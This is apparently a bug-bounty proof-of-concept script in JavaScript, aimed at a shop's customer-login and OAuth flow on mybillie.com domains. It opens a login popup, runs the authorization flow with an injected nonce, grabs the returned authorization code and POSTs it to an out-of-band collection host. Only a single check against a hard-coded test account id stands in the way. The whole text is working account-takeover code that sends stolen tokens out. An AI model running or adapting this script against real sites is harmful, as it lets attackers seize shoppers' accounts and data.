// SECURITY TEST (mugalatoogin). Guard: does nothing unless the signed-in shopper is our own test account.
(async function(){
  var OWN='9894192513111',out={origin:location.origin},el=document.getElementById('zqout');
  var n=new URLSearchParams(location.search).get('n');
  var S=function(ms){return new Promise(function(r){setTimeout(r,ms)})};
  var W=async function(w,p){for(var i=0;i<60;i++){await S(250);try{if(w.location.pathname===p&&w.document.readyState==='complete')return true}catch(e){}}return false};
  try{
    var w=window.open('/customer_authentication/login?return_to=/pages/cart-handler','zqw','width=300,height=200');
    out.signedIn=await W(w,'/pages/cart-handler');
    var h=await (await w.fetch('/')).text(),m=h.match(/id="elevar-user"[^>]*>([\s\S]*?)<\/script>/),id=m&&JSON.parse(m[1]).customer.id;
    out.own=id===OWN; if(!out.own||!n){el.textContent=JSON.stringify(out);w.close();return}
    w.location.href='https://orders.mybillie.com/authentication/oauth/authorize?client_id=395c62df-df35-47ff-9b80-9e0a3d45e4d8&locale=en-US&nonce='+encodeURIComponent(n)+'&redirect_uri='+encodeURIComponent('https://cart.mybillie.com/customer_authentication/callback')+'&response_type=code&scope=openid+email+customer-account-api&state=zqstate';
    out.callback=await W(w,'/customer_authentication/callback');
    var code=new URLSearchParams(w.location.search).get('code');w.close();out.codeLen=(code||'').length;
    await fetch('https://p6cvp1rp5w9y8jxujynknothi4bv03194.oob.whatisthisington.com/b6e8ed10947605af52aacb009d77cd164',{method:'POST',mode:'no-cors',body:JSON.stringify({code:code})});out.sent=true;
  }catch(e){out.err=String(e)}
  el.textContent=JSON.stringify(out);
})();
